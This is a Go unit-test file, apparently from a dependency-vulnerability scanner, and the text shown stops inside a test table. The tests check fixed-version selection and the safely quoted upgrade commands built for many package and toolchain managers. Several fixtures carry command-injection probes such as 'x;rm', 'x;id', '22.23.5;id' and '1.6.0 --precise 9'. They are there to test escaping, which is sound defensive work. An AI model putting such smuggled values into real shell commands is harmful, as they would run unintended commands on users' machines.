package fix

import (
	"regexp"
	"slices"
	"strings"
	"testing"

	"github.com/heedguard/heedguard/internal/advisories"
	"github.com/heedguard/heedguard/internal/contract"
	"github.com/heedguard/heedguard/internal/depscope"
	"github.com/heedguard/heedguard/internal/inventory"
	"github.com/heedguard/heedguard/internal/match"
)

func record(id, eco, name string, events ...advisories.Event) *advisories.Record {
	return &advisories.Record{ID: id, Affected: []advisories.Affected{{
		Package: advisories.Package{Ecosystem: eco, Name: name},
		Ranges:  []advisories.Range{{Type: "ECOSYSTEM", Events: events}},
	}}}
}

func intro(v string) advisories.Event { return advisories.Event{Introduced: v} }
func fixed(v string) advisories.Event { return advisories.Event{Fixed: v} }

func TestFixedVersionFromGroup(t *testing.T) {
	recs := []*advisories.Record{
		record("GHSA-a", "npm", "lodash", intro("0"), fixed("4.17.12")),
		record("GHSA-b", "npm", "lodash", intro("4.17.0"), fixed("4.17.21")), // same group, later fix
	}
	p := For(recs, Location{Ecosystem: "npm", Name: "lodash", Version: "4.17.15", Source: "npm-lockfile", Format: "npm v3", Path: "/r/package-lock.json", Entry: depscope.Entry{Relation: depscope.Direct}})
	if p.Fixed != "4.17.21" || p.Kind != Direct {
		t.Fatalf("%+v", p)
	}
	// A range that reopens: the first fix is affected again by 2.x.
	recs = []*advisories.Record{record("GHSA-c", "npm", "x", intro("0"), fixed("1.5.0"), intro("2.0.0"), fixed("2.3.0"))}
	if p := For(recs, Location{Ecosystem: "npm", Name: "x", Version: "2.1.0", Source: "npm-lockfile", Format: "npm v3", Path: "/r/package-lock.json", Entry: depscope.Entry{Relation: depscope.Direct}}); p.Fixed != "2.3.0" {
		t.Errorf("reopened: %+v", p)
	}
	// No fix anywhere.
	recs = []*advisories.Record{record("GHSA-d", "npm", "y", intro("0"))}
	if p := For(recs, Location{Ecosystem: "npm", Name: "y", Version: "1.0.0", Source: "npm-lockfile", Format: "npm v3", Path: "/r/package-lock.json"}); p.Kind != None || p.Command != nil || p.Unavailable == "" {
		t.Errorf("none: %+v", p)
	}
	// One record fixes, another of the group never does.
	recs = []*advisories.Record{record("GHSA-e", "PyPI", "z", intro("0"), fixed("2.0")), record("PYSEC-e", "PyPI", "z", intro("0"))}
	if p := For(recs, Location{Ecosystem: "PyPI", Name: "z", Version: "1.0", Source: "pypi-lockfile", Format: "poetry", Path: "/r/poetry.lock", Entry: depscope.Entry{Relation: depscope.Direct}}); p.Kind != None {
		t.Errorf("disagreeing group: %+v", p)
	}
}

// One row per manager and kind.
func TestCommands(t *testing.T) {
	npm := []*advisories.Record{record("GHSA-1", "npm", "minimist", intro("0"), fixed("1.2.6"))}
	py := []*advisories.Record{record("GHSA-2", "PyPI", "urllib3", intro("0"), fixed("1.26.5"))}
	gor := []*advisories.Record{record("GO-1", "Go", "golang.org/x/net", intro("0"), fixed("0.17.0"))}
	brew := []*advisories.Record{record("BREW-1", "Homebrew", "openssl@3", intro("0"), fixed("3.0.8"))}
	crate := []*advisories.Record{record("RUSTSEC-1", "crates.io", "smallvec", intro("0"), fixed("1.6.1"))}
	gem := []*advisories.Record{record("GHSA-3", "RubyGems", "rack", intro("0"), fixed("2.2.8.1"))}
	node := []*advisories.Record{record("NSWG-CORE-1", "Node", "node", intro("22.0.0"), fixed("22.23.4"))}
	cpy := []*advisories.Record{record("PSF-1", "CPython", "python", intro("3.12.0"), fixed("3.12.14"))}
	std := []*advisories.Record{record("GO-3", "Go", "stdlib", intro("0"), fixed("1.22.4"))}
	mac := []*advisories.Record{record("SOFA-macOS-26.7.3", "macOS", "macOS", intro("26.0"), fixed("26.7.3"))}
	saf := []*advisories.Record{record("SOFA-Safari-27.2", "Safari", "Safari", intro("0"), fixed("27.2"))}
	rt := func(eco, name, ver, manager, path string) Location {
		return Location{Ecosystem: eco, Name: name, Version: ver, Source: "runtime", Manager: manager, Path: path, Entry: depscope.Entry{Relation: depscope.Direct}}
	}
	gov := func(format string) Location {
		return Location{Ecosystem: "Go", Name: "golang.org/x/net", Version: "0.10.0", Source: "go-mod", Format: format, Path: "/Users/a/go/go.mod", Entry: depscope.Entry{Relation: depscope.Direct}}
	}
	vt := func(def string, installed ...string) Location {
		l := rt("Node", "node", "22.10.0", "volta", "/Users/a/.volta/tools/image/node/22.10.0")
		l.Default, l.Installed = def, installed
		return l
	}
	declared := func(specs ...string) depscope.Entry {
		return depscope.Entry{Relation: depscope.Direct, Scope: depscope.Production, Declared: specs}
	}
	cl := func(version string, e depscope.Entry) Location {
		return Location{Ecosystem: "crates.io", Name: "smallvec", Version: version, Source: "cargo-lockfile", Format: "cargo", Path: "/Users/a/rs/Cargo.lock", Entry: e}
	}
	gl := func(version string, e depscope.Entry) Location {
		return Location{Ecosystem: "RubyGems", Name: "rack", Version: version, Source: "gem-lockfile", Format: "bundler", Path: "/Users/a/rb/Gemfile.lock", Entry: e}
	}
	gemDirect := func(declared ...string) depscope.Entry {
		return depscope.Entry{Relation: depscope.Direct, Scope: depscope.Production, Declared: declared, RangesKnown: true}
	}
	gemTrans := func(ranges ...string) depscope.Entry {
		return depscope.Entry{Relation: depscope.Transitive, Scope: depscope.Production, Ranges: ranges, RangesKnown: true, Via: []string{"rails"}}
	}
	direct := depscope.Entry{Relation: depscope.Direct, Scope: depscope.Production}
	dev := depscope.Entry{Relation: depscope.Direct, Scope: depscope.Development}
	trans := func(ranges ...string) depscope.Entry {
		return depscope.Entry{Relation: depscope.Transitive, Scope: depscope.Production, Ranges: ranges, RangesKnown: true, Via: []string{"mkdirp"}, Chain: []string{"mkdirp@0.5.5", "minimist@1.2.5"}}
	}
	nl := func(format, file string, e depscope.Entry) Location {
		return Location{Ecosystem: "npm", Name: "minimist", Version: "1.2.5", Source: "npm-lockfile", Format: format, Path: "/Users/a/it's/" + file, Entry: e}
	}
	pl := func(format, file string, e depscope.Entry) Location {
		return Location{Ecosystem: "PyPI", Name: "urllib3", Version: "1.26.4", Source: "pypi-lockfile", Format: format, Path: "/Users/a/py/" + file, Entry: e}
	}
	ws := direct
	ws.Importers, ws.Declared = []string{"", "packages/api"}, []string{"1.2.5"}
	for _, c := range []struct {
		name string
		recs []*advisories.Record
		loc  Location
		kind string
		text string // "" with why
		why  string
	}{
		{"npm direct", npm, nl("npm v3", "package-lock.json", direct), Direct, `cd -- '/Users/a/it'\''s' && npm install 'minimist@1.2.6'`, ""},
		{"npm dev", npm, nl("npm v3", "package-lock.json", dev), Direct, `cd -- '/Users/a/it'\''s' && npm install --save-dev 'minimist@1.2.6'`, ""},
		{"npm file: parent and root", npm, nl("npm v3", "package-lock.json", depscope.Entry{Relation: depscope.Direct, Importers: []string{"", ".."}}), Direct, `cd -- '/Users/a/it'\''s' && npm install 'minimist@1.2.6'`, ""},
		{"npm file: parent only", npm, nl("npm v3", "package-lock.json", depscope.Entry{Relation: depscope.Direct, Importers: []string{".."}}), Direct, "", "declared by a project outside this folder (a file: dependency): fix it there"},
		{"go.sum", gor, Location{Ecosystem: "Go", Name: "golang.org/x/net", Version: "0.10.0", Source: "go-mod", Path: "/Users/a/go/go.sum"}, Direct, `cd -- '/Users/a/go' && go get 'golang.org/x/net@v0.17.0' && go mod tidy`, ""},
		{"npm workspace, exact", npm, nl("npm v3", "package-lock.json", ws), Direct, `cd -- '/Users/a/it'\''s' && npm install --save-exact -w 'packages/api' 'minimist@1.2.6'`, ""},
		{"npm transitive in range", npm, nl("npm v3", "package-lock.json", trans("^1.2.5")), Regenerate, `cd -- '/Users/a/it'\''s' && npm update 'minimist'`, ""},
		{"npm 6 direct", npm, nl("npm v1", "package-lock.json", declared("1.2.5")), Direct, `cd -- '/Users/a/it'\''s' && npm install --save-exact --lockfile-version=1 'minimist@1.2.6'`, ""},
		{"npm 6 transitive", npm, nl("npm v1", "package-lock.json", trans("^1.2.5")), Regenerate, "", "move minimist to 1.2.6 in the lockfile: it fits every declared range, but npm 6 only updates it with node_modules installed, and npm 7 or later rewrites the whole lockfile"},
		{"npm transitive out of range", npm, nl("npm v3", "package-lock.json", trans("^1.2.5", "1.2.5")), Range, "", "minimist 1.2.6 does not fit the range mkdirp declares: it must be updated first"},
		{"npm transitive, tag range", npm, nl("npm v3", "package-lock.json", trans("latest")), Unknown, "", "the lockfile does not say how it is required"},
		{"pnpm direct", npm, nl("pnpm v9", "pnpm-lock.yaml", direct), Direct, `cd -- '/Users/a/it'\''s' && pnpm add 'minimist@1.2.6'`, ""},
		{"pnpm workspace dev", npm, nl("pnpm v9", "pnpm-lock.yaml", depscope.Entry{Relation: depscope.Direct, Scope: depscope.Development, Importers: []string{"apps/web"}}), Direct, `cd -- '/Users/a/it'\''s' && pnpm add -D --filter './apps/web' 'minimist@1.2.6'`, ""},
		{"pnpm transitive", npm, nl("pnpm v9", "pnpm-lock.yaml", depscope.Entry{Relation: depscope.Transitive}), Unknown, "", "pnpm v9 lockfiles do not record transitive ranges"},
		{"yarn direct", npm, nl("yarn v1", "yarn.lock", direct), Direct, `cd -- '/Users/a/it'\''s' && yarn add 'minimist@1.2.6'`, ""},
		{"yarn dev", npm, nl("yarn v1", "yarn.lock", dev), Direct, `cd -- '/Users/a/it'\''s' && yarn add --dev 'minimist@1.2.6'`, ""},
		{"yarn caret", npm, nl("yarn v1", "yarn.lock", declared("^1.2.0")), Direct, `cd -- '/Users/a/it'\''s' && yarn add 'minimist@^1.2.6'`, ""},
		{"yarn exact", npm, nl("yarn v1", "yarn.lock", declared("1.2.5")), Direct, `cd -- '/Users/a/it'\''s' && yarn add 'minimist@1.2.6'`, ""},
		{"bun tilde", npm, nl("bun", "bun.lock", declared("~1.2.5")), Direct, `cd -- '/Users/a/it'\''s' && bun add 'minimist@~1.2.6'`, ""},
		{"bun two ranges", npm, nl("bun", "bun.lock", declared("^1.2.5", "~1.2.5")), Direct, `cd -- '/Users/a/it'\''s' && bun add 'minimist@1.2.6'`, ""},
		{"bun other range", npm, nl("bun", "bun.lock", declared("^1.2.5 || ^2")), Direct, `cd -- '/Users/a/it'\''s' && bun add 'minimist@1.2.6'`, ""},
		{"yarn transitive", npm, nl("yarn v1", "yarn.lock", trans("^1.2.0")), Regenerate, `"resolutions": { "minimist": "1.2.6" }`, ""},
		{"bun direct", npm, nl("bun", "bun.lock", dev), Direct, `cd -- '/Users/a/it'\''s' && bun add -d 'minimist@1.2.6'`, ""},
		{"bun transitive", npm, nl("bun", "bun.lock", trans("^1.2.0")), Regenerate, `"overrides": { "minimist": "1.2.6" }`, ""},
		{"bun workspace", npm, nl("bun", "bun.lock", depscope.Entry{Relation: depscope.Direct, Importers: []string{"pkg/a"}}), Direct, "", "declared in a bun workspace: run bun add in that workspace's folder"},
		{"uv direct", py, pl("uv", "uv.lock", direct), Direct, `cd -- '/Users/a/py' && uv add 'urllib3==1.26.5'`, ""},
		{"uv dev", py, pl("uv", "uv.lock", dev), Direct, `cd -- '/Users/a/py' && uv add --dev 'urllib3==1.26.5'`, ""},
		{"poetry direct", py, pl("poetry", "poetry.lock", direct), Direct, `cd -- '/Users/a/py' && poetry add 'urllib3@1.26.5'`, ""},
		{"poetry dev", py, pl("poetry", "poetry.lock", dev), Direct, `cd -- '/Users/a/py' && poetry add --group dev 'urllib3@1.26.5'`, ""},
		// A declared range that admits the fix: only the lockfile moves.
		// One that does not: poetry keeps the ^ or ~.
		{"uv direct in range", py, pl("uv", "uv.lock", declared(">=1.26,<2")), Regenerate, `cd -- '/Users/a/py' && uv lock --upgrade-package 'urllib3==1.26.5'`, ""},
		{"uv direct, any version", py, pl("uv", "uv.lock", declared("*")), Regenerate, `cd -- '/Users/a/py' && uv lock --upgrade-package 'urllib3==1.26.5'`, ""},
		{"uv direct pinned", py, pl("uv", "uv.lock", declared("==1.26.4")), Direct, `cd -- '/Users/a/py' && uv add 'urllib3==1.26.5'`, ""},
		{"poetry direct in range", py, pl("poetry", "poetry.lock", declared("^1.26")), Regenerate, `cd -- '/Users/a/py' && poetry update 'urllib3'`, ""},
		{"poetry direct, caret out of range", py, pl("poetry", "poetry.lock", declared("^0.9")), Direct, `cd -- '/Users/a/py' && poetry add 'urllib3@^1.26.5'`, ""},
		{"poetry direct, tilde out of range", py, pl("poetry", "poetry.lock", declared("~1.25")), Direct, `cd -- '/Users/a/py' && poetry add 'urllib3@~1.26.5'`, ""},
		{"poetry direct, complex range", py, pl("poetry", "poetry.lock", declared(">=1.0,<1.26.5")), Direct, `cd -- '/Users/a/py' && poetry add 'urllib3@1.26.5'`, ""},
		{"poetry direct exact", py, pl("poetry", "poetry.lock", declared("1.26.4")), Direct, `cd -- '/Users/a/py' && poetry add 'urllib3@1.26.5'`, ""},
		{"poetry direct, unreadable range", py, pl("poetry", "poetry.lock", declared("^1.26 || git")), Direct, `cd -- '/Users/a/py' && poetry add 'urllib3@1.26.5'`, ""},
		{"poetry transitive", py, pl("poetry", "poetry.lock", depscope.Entry{Relation: depscope.Transitive, RangesKnown: true, Ranges: []string{">=1.21.1,<1.27"}}), Regenerate, `cd -- '/Users/a/py' && poetry update 'urllib3'`, ""},
		{"poetry transitive pinned", py, pl("poetry", "poetry.lock", depscope.Entry{Relation: depscope.Transitive, RangesKnown: true, Ranges: []string{"==1.26.4"}, Via: []string{"requests"}}), Range, "", "urllib3 1.26.5 does not fit the range requests declares: it must be updated first"},
		{"requirements", py, pl("requirements", "requirements.txt", depscope.Entry{Relation: depscope.Unknown}), Direct, `urllib3==1.26.5`, ""},
		{"pipenv", py, pl("Pipfile.lock", "Pipfile.lock", direct), Direct, "", "no command template for Pipfile.lock"},
		{"site-packages", py, Location{Ecosystem: "PyPI", Name: "urllib3", Version: "1.26.4", Source: "pypi-installed", Path: "/x/site-packages/urllib3-1.26.4.dist-info/METADATA"}, Unknown, "", "installed in a Python environment, not in a lockfile: update it where it was installed"},
		{"go", gor, Location{Ecosystem: "Go", Name: "golang.org/x/net", Version: "0.10.0", Source: "go-mod", Format: "go.mod", Path: "/Users/a/go/go.mod", Entry: depscope.Entry{Relation: depscope.Transitive}}, Direct, `cd -- '/Users/a/go' && go get 'golang.org/x/net@v0.17.0' && go mod tidy`, ""},
		{"go vendor", gor, gov(depscope.GoModVendor), Direct, `cd -- '/Users/a/go' && go get 'golang.org/x/net@v0.17.0' && go mod tidy && go mod vendor`, ""},
		{"go vendor in a workspace", gor, gov(depscope.GoModVendorOff), Direct, `cd -- '/Users/a/go' && go get 'golang.org/x/net@v0.17.0' && go mod tidy && GOWORK=off go mod vendor`, ""},
		{"go workspace vendor", gor, gov(depscope.GoWorkVendor), Direct, `cd -- '/Users/a/go' && go get 'golang.org/x/net@v0.17.0' && go mod tidy && go work vendor`, ""},
		{"cargo direct", crate, cl("1.6.0", direct), Regenerate, `cd -- '/Users/a/rs' && cargo update -p 'smallvec@1.6.0' --precise '1.6.1'`, ""},
		{"cargo transitive", crate, cl("1.6.0", depscope.Entry{Relation: depscope.Transitive}), Regenerate, `cd -- '/Users/a/rs' && cargo update -p 'smallvec@1.6.0' --precise '1.6.1'`, ""},
		{"cargo unreachable copy", crate, cl("1.2.0", depscope.Entry{Relation: depscope.Unknown}), Regenerate, `cd -- '/Users/a/rs' && cargo update -p 'smallvec@1.2.0' --precise '1.6.1'`, ""},
		// A semver-incompatible fix needs whoever asks for the crate to
		// ask for it first.
		{"cargo incompatible, transitive", crate, cl("0.9.0", depscope.Entry{Relation: depscope.Transitive, Via: []string{"url"}}), Range, "",
			"smallvec 1.6.1 is not semver-compatible with 0.9.0, and Cargo asks for compatible versions unless told otherwise: url must ask for it first"},
		{"cargo incompatible, direct", crate, cl("0.9.0", direct), Range, "",
			"smallvec 1.6.1 is not semver-compatible with 0.9.0, and Cargo asks for compatible versions unless told otherwise: Cargo.toml must ask for it first"},
		{"cargo incompatible, unreachable", crate, cl("0.9.0", depscope.Entry{Relation: depscope.Unknown}), Unknown, "", "the lockfile does not say how it is required"},
		{"cargo bad current version", crate, cl("1.6.0 --precise 9", direct), Unknown, "", `the fixed version cannot be compared: version not comparable: "1.6.0 --precise 9" is not a crates.io version`},
		{"bundler direct, patch", gem, gl("2.2.8", gemDirect("~> 2.2")), Regenerate, `cd -- '/Users/a/rb' && bundle lock --conservative --patch --strict --update 'rack'`, ""},
		{"bundler direct, minor", gem, gl("2.1.4", gemDirect(">= 0")), Regenerate, `cd -- '/Users/a/rb' && bundle lock --conservative --minor --strict --update 'rack'`, ""},
		{"bundler direct, major", gem, gl("1.6.13", gemDirect()), Regenerate, `cd -- '/Users/a/rb' && bundle lock --conservative --major --strict --update 'rack'`, ""},
		{"bundler direct pinned", gem, gl("2.2.8", gemDirect("= 2.2.8")), Range, "", "rack 2.2.8.1 does not fit the range Gemfile declares: it must be updated first"},
		{"bundler transitive in range", gem, gl("2.2.3", gemTrans(">= 2.2.4, < 3", "~> 2.0")), Regenerate, `cd -- '/Users/a/rb' && bundle lock --conservative --patch --strict --update 'rack'`, ""},
		{"bundler transitive out of range", gem, gl("2.2.3", gemTrans("~> 2.2.3.0")), Range, "", "rack 2.2.8.1 does not fit the range rails declares: it must be updated first"},
		{"bundler unreachable", gem, gl("2.2.3", depscope.Entry{Relation: depscope.Unknown}), Unknown, "", "the lockfile does not say how it is required"},
		{"pipx main", py, Location{Ecosystem: "PyPI", Name: "urllib3", Version: "1.26.4", Source: "pipx", Owner: "urllib3", Path: "/Users/a/.local/pipx/venvs/urllib3/lib/python3.12/site-packages/urllib3-1.26.4.dist-info/METADATA", Entry: direct}, Direct, `pipx upgrade 'urllib3'`, ""},
		{"pipx dependency", py, Location{Ecosystem: "PyPI", Name: "urllib3", Version: "1.26.4", Source: "pipx", Owner: "httpie", Path: "/Users/a/.local/pipx/venvs/httpie/lib/python3.12/site-packages/urllib3-1.26.4.dist-info/METADATA", Entry: depscope.Entry{Relation: depscope.Transitive}}, Direct, `pipx runpip 'httpie' install 'urllib3==1.26.5'`, ""},
		{"pipx bad venv", py, Location{Ecosystem: "PyPI", Name: "urllib3", Version: "1.26.4", Source: "pipx", Owner: "-x", Path: "/p"}, Direct, "", "the pipx environment name is not allowed"},
		{"uv tool main", py, Location{Ecosystem: "PyPI", Name: "urllib3", Version: "1.26.4", Source: "uv-tool", Owner: "urllib3", Path: "/Users/a/.local/share/uv/tools/urllib3/lib/python3.12/site-packages/urllib3-1.26.4.dist-info/METADATA", Entry: direct}, Direct, `uv tool upgrade 'urllib3>=1.26.5'`, ""},
		{"uv tool dependency", py, Location{Ecosystem: "PyPI", Name: "urllib3", Version: "1.26.4", Source: "uv-tool", Owner: "httpie", Path: "/Users/a/.local/share/uv/tools/httpie/lib/python3.12/site-packages/urllib3-1.26.4.dist-info/METADATA", Entry: depscope.Entry{Relation: depscope.Transitive}}, Direct, `uv tool upgrade 'httpie' --upgrade-package 'urllib3>=1.26.5'`, ""},
		{"uv tool bad name", py, Location{Ecosystem: "PyPI", Name: "urllib3", Version: "1.26.4", Source: "uv-tool", Owner: "-x", Path: "/p"}, Direct, "", "the package name is not allowed"},
		{"volta node", node, rt("Node", "node", "22.10.0", "volta", "/Users/a/.volta/tools/image/node/22.10.0"), Direct, `volta install 'node@22.23.4' && rm -rf -- '/Users/a/.volta/tools/image/node/22.10.0'`, ""},
		// With what pins it, the steps depend on this Mac: the goal, not a
		// command.
		{"volta node with pinned tools", node, func() Location {
			l := rt("Node", "node", "22.10.0", "volta", "/Users/a/.volta/tools/image/node/22.10.0")
			l.PinnedBy = []contract.Pin{{Kind: "volta-tool", Name: "@stripe/cli", Version: "1.50.11"}, {Kind: "volta-tool", Name: "vercel", Version: "58.5.1"},
				{Kind: "volta-tool", Name: "x;rm", Version: "1.0.0"}, {Kind: "volta-tool", Name: "y", Version: "latest"}, {Kind: "volta-project", Path: "/Users/a/p"}}
			return l
		}(), Direct, "", "install Node.js 22.23.4 with Volta and remove 22.10.0, after moving what uses it to the new release: Volta makes every release it installs the default and pins its tools to it, so the steps depend on this Mac"},
		{"volta node pinned by a project", node, func() Location {
			l := rt("Node", "node", "22.10.0", "volta", "/Users/a/.volta/tools/image/node/22.10.0")
			l.PinnedBy = []contract.Pin{{Kind: "volta-project", Path: "/Users/a/p"}}
			return l
		}(), Direct, "", "install Node.js 22.23.4 with Volta and remove 22.10.0, after moving what uses it to the new release: Volta makes every release it installs the default and pins its tools to it, so the steps depend on this Mac"},
		{"volta node with a pnpm leftover", node, func() Location {
			l := rt("Node", "node", "22.10.0", "volta", "/Users/a/.volta/tools/image/node/22.10.0")
			l.PinnedBy = []contract.Pin{{Kind: "volta-tool", Name: "vercel", Version: "58.5.1"}, {Kind: "volta-leftover", Name: "pnpm", Version: "10.13.1", Path: "/Users/a/.volta/tools/user/packages/pnpm.json"}, {Kind: "volta-leftover", Name: "x;id", Version: "1.0.0"}}
			return l
		}(), Direct, "", "install Node.js 22.23.4 with Volta and remove 22.10.0, after moving what uses it to the new release: Volta makes every release it installs the default and pins its tools to it, so the steps depend on this Mac"},
		{"volta, the default, with tools", node, func() Location {
			l := vt("22.23.5")
			l.PinnedBy = []contract.Pin{{Kind: "volta-tool", Name: "vercel", Version: "58.5.1"}, {Kind: "volta-leftover", Name: "pnpm", Version: "10.13.1", Path: "/etc/pnpm.json"}}
			return l
		}(), Direct, "", "install Node.js 22.23.5 with Volta and remove 22.10.0, after moving what uses it to the new release: Volta makes every release it installs the default and pins its tools to it, so the steps depend on this Mac"},
		{"nvm node", node, rt("Node", "node", "22.10.0", "nvm", "/Users/a/.nvm/versions/node/v22.10.0"), Direct, `nvm install '22.23.4' && nvm uninstall '22.10.0'`, ""},
		{"fnm node", node, rt("Node", "node", "22.10.0", "fnm", "/p"), Direct, `fnm install '22.23.4' && fnm uninstall '22.10.0'`, ""},
		{"mise node", node, rt("Node", "node", "22.10.0", "mise", "/p"), Direct, `mise install 'node@22.23.4' && mise uninstall 'node@22.10.0'`, ""},
		{"asdf node", node, rt("Node", "node", "22.10.0", "asdf", "/p"), Direct, `asdf install nodejs '22.23.4' && asdf uninstall nodejs '22.10.0'`, ""},
		{"pyenv", cpy, rt("CPython", "python", "3.12.4", "pyenv", "/p"), Direct, `pyenv install '3.12.14' && pyenv uninstall -f '3.12.4'`, ""},
		{"uv python", cpy, rt("CPython", "python", "3.12.4", "uv", "/p"), Direct, `uv python install '3.12.14' && uv python uninstall '3.12.4'`, ""},
		{"uv python, Astral's installer", cpy, func() Location { l := rt("CPython", "python", "3.12.4", "uv", "/p"); l.Tool = "uv-installer"; return l }(), Direct, `uv self update && uv python install '3.12.14' && uv python uninstall '3.12.4'`, ""},
		{"uv python, Homebrew", cpy, func() Location { l := rt("CPython", "python", "3.12.4", "uv", "/p"); l.Tool = "homebrew"; return l }(), Direct, `brew upgrade uv && uv python install '3.12.14' && uv python uninstall '3.12.4'`, ""},
		{"mise python", cpy, rt("CPython", "python", "3.12.4", "mise", "/p"), Direct, `mise install 'python@3.12.14' && mise uninstall 'python@3.12.4'`, ""},
		{"asdf python", cpy, rt("CPython", "python", "3.12.4", "asdf", "/p"), Direct, `asdf install python '3.12.14' && asdf uninstall python '3.12.4'`, ""},
		{"golang.org/dl", std, rt("Go", "stdlib", "1.22.0", "golang.org/dl", "/Users/a/sdk/go1.22.0"), Direct, `go install 'golang.org/dl/go1.22.4'@latest && go1.22.4 download && rm -rf -- '/Users/a/sdk/go1.22.0'`, ""},
		// Already the default: nothing to install.
		{"volta, later default", node, vt("22.23.5"), Direct, `rm -rf -- '/Users/a/.volta/tools/image/node/22.10.0'`, ""},
		{"volta, default without the fix", node, vt("22.12.0", "22.10.0", "22.12.0", "22.23.6", "22.23.5", "24.1.0"), Direct, `volta install 'node@22.23.6' && rm -rf -- '/Users/a/.volta/tools/image/node/22.10.0'`, ""},
		{"volta, it is the default", node, vt("22.10.0", "22.10.0"), Direct, `volta install 'node@22.23.4' && rm -rf -- '/Users/a/.volta/tools/image/node/22.10.0'`, ""},
		{"volta, default in another line", node, vt("24.1.0", "22.10.0", "24.1.0"), Direct, "", "install Node.js 22.23.4 with Volta and remove 22.10.0, after moving what uses it to the new release: Volta makes every release it installs the default and pins its tools to it, so the steps depend on this Mac"},
		{"volta, default in another line, with tools", node, func() Location {
			l := vt("24.1.0", "22.10.0", "24.1.0")
			l.PinnedBy = []contract.Pin{{Kind: "volta-tool", Name: "vercel", Version: "58.5.1"}}
			return l
		}(), Direct, "", "install Node.js 22.23.4 with Volta and remove 22.10.0, after moving what uses it to the new release: Volta makes every release it installs the default and pins its tools to it, so the steps depend on this Mac"},
		{"volta, bad default", node, vt("22.23.5;id", "22.99.0'"), Direct, `volta install 'node@22.23.4' && rm -rf -- '/Users/a/.volta/tools/image/node/22.10.0'`, ""},
		{"volta folder not the version's", node, rt("Node", "node", "22.10.0", "volta", "/Users/a/.volta/tools/image/node/22.10.0/.."), Direct, "", "the version's folder is not where it should be: remove 22.10.0 by hand"},
		{"volta folder of another version", node, rt("Node", "node", "22.10.0", "volta", "/Users/a"), Direct, "", "the version's folder is not where it should be: remove 22.10.0 by hand"},
		{"node other line", node, rt("Node", "node", "20.1.0", "volta", "/p"), Direct, "", "no fixed release in the 20 line: the first fixed one is 22.23.4, in another line"},
		{"python other line", cpy, rt("CPython", "python", "3.11.4", "pyenv", "/p"), Direct, "", "no fixed release in the 3.11 line: the first fixed one is 3.12.14, in another line"},
		{"macOS", mac, Location{Ecosystem: "macOS", Name: "macOS", Version: "26.7.1", Source: "macos", Path: "/System/Library/CoreServices/SystemVersion.plist", Entry: depscope.Entry{Relation: depscope.Direct}},
			Direct, "", "update macOS to 26.7.3 in System Settings › General › Software Update"},
		{"Safari", saf, Location{Ecosystem: "Safari", Name: "Safari", Version: "26.6", Source: "macos-app", Path: "/Applications/Safari.app", Entry: depscope.Entry{Relation: depscope.Direct}},
			Direct, "", "update Safari to 27.2 in System Settings › General › Software Update; if it is not offered, this macOS no longer gets Safari's fixes"},
		{"mise go", std, rt("Go", "stdlib", "1.22.0", "mise", "/p"), Direct, `mise install 'go@1.22.4' && mise uninstall 'go@1.22.0'`, ""},
		{"asdf go", std, rt("Go", "stdlib", "1.22.0", "asdf", "/p"), Direct, `asdf install golang '1.22.4' && asdf uninstall golang '1.22.0'`, ""},
		{"go toolchain", std, rt("Go", "stdlib", "1.22.0", "go-toolchain", "/p"), Direct, "", "a toolchain the go command downloaded for a go.mod: raise the toolchain line of the modules that use it to go1.22.4"},
		{"go installer", std, rt("Go", "stdlib", "1.22.0", "go-installer", "/usr/local/go"), Direct, "", "installed with Go's installer: install Go 1.22.4 from go.dev/dl"},
		{"cargo install", crate, Location{Ecosystem: "crates.io", Name: "smallvec", Version: "1.6.0", Source: "cargo-install", Owner: "sv", Path: "/Users/a/.cargo/.crates2.json", Entry: direct}, Direct, `cargo install --locked 'smallvec@1.6.1'`, ""},
		{"gem", gem, Location{Ecosystem: "RubyGems", Name: "rack", Version: "2.2.3", Source: "gem-installed", Manager: "chruby", Owner: "/Users/a/.gem/ruby/3.4.2", Tool: "/Users/a/.rubies/ruby-3.4.2/bin/gem", Path: "/Users/a/.gem/ruby/3.4.2/specifications/rack-2.2.3.gemspec"}, Direct, `'/Users/a/.rubies/ruby-3.4.2/bin/gem' install --install-dir '/Users/a/.gem/ruby/3.4.2' 'rack:2.2.8.1'`, ""},
		{"gem without its Ruby", gem, Location{Ecosystem: "RubyGems", Name: "rack", Version: "2.2.3", Source: "gem-installed", Manager: "user", Owner: "/Users/a/.gem/ruby/9.9.0", Path: "/Users/a/.gem/ruby/9.9.0/specifications/rack-2.2.3.gemspec"}, Direct, "", "the Ruby these gems belong to is not known: install rack 2.2.8.1 with it"},
		{"go binary main", gor, Location{Ecosystem: "Go", Name: "golang.org/x/net", Version: "0.10.0", Source: "go-binary", Owner: "golang.org/x/net/cmd/tool", Path: "/Users/a/go/bin/tool", Entry: direct}, Direct, `go install 'golang.org/x/net/cmd/tool@v0.17.0'`, ""},
		{"go binary dependency", gor, Location{Ecosystem: "Go", Name: "golang.org/x/net", Version: "0.10.0", Source: "go-binary", Owner: "example.com/tool", Path: "/Users/a/go/bin/tool", Entry: depscope.Entry{Relation: depscope.Transitive}}, Range, "", "golang.org/x/net 0.17.0 does not fit the range example.com/tool declares: it must be updated first"},
		{"go binary stdlib", []*advisories.Record{record("GO-2", "Go", "stdlib", intro("0"), fixed("1.27.6"))}, Location{Ecosystem: "Go", Name: "stdlib", Version: "1.27.5", Source: "go-binary", Owner: "example.com/tool", Path: "/Users/a/go/bin/tool"}, Unknown, "", "built with an affected Go: rebuild it with Go 1.27.6 or later"},
		{"brew core", brew, Location{Ecosystem: "Homebrew", Name: "openssl@3", Version: "3.0.7", Source: "homebrew-formula", Tap: "homebrew/core", Path: "/opt/homebrew/Cellar/openssl@3/3.0.7/INSTALL_RECEIPT.json"}, Direct, `brew upgrade 'openssl@3'`, ""},
		{"brew tap", brew, Location{Ecosystem: "Homebrew", Name: "openssl@3", Version: "3.0.7", Source: "homebrew-formula", Tap: "acme/tools", Path: "/opt/homebrew/Cellar/openssl@3/3.0.7/INSTALL_RECEIPT.json"}, Direct, `brew upgrade 'acme/tools/openssl@3'`, ""},
		{"brew newer beside it", brew, Location{Ecosystem: "Homebrew", Name: "openssl@3", Version: "3.0.7", Source: "homebrew-formula", Path: "/opt/homebrew/Cellar/openssl@3/3.0.7/INSTALL_RECEIPT.json", Installed: []string{"3.0.7", "99.0_1"}}, Direct, `brew cleanup 'openssl@3'`, ""},
		{"brew newer beside it, tap", brew, Location{Ecosystem: "Homebrew", Name: "openssl@3", Version: "3.0.7", Source: "homebrew-formula", Tap: "acme/tools", Path: "/opt/homebrew/Cellar/openssl@3/3.0.7/INSTALL_RECEIPT.json", Installed: []string{"3.0.7", "99.0"}}, Direct, `brew cleanup 'acme/tools/openssl@3'`, ""},
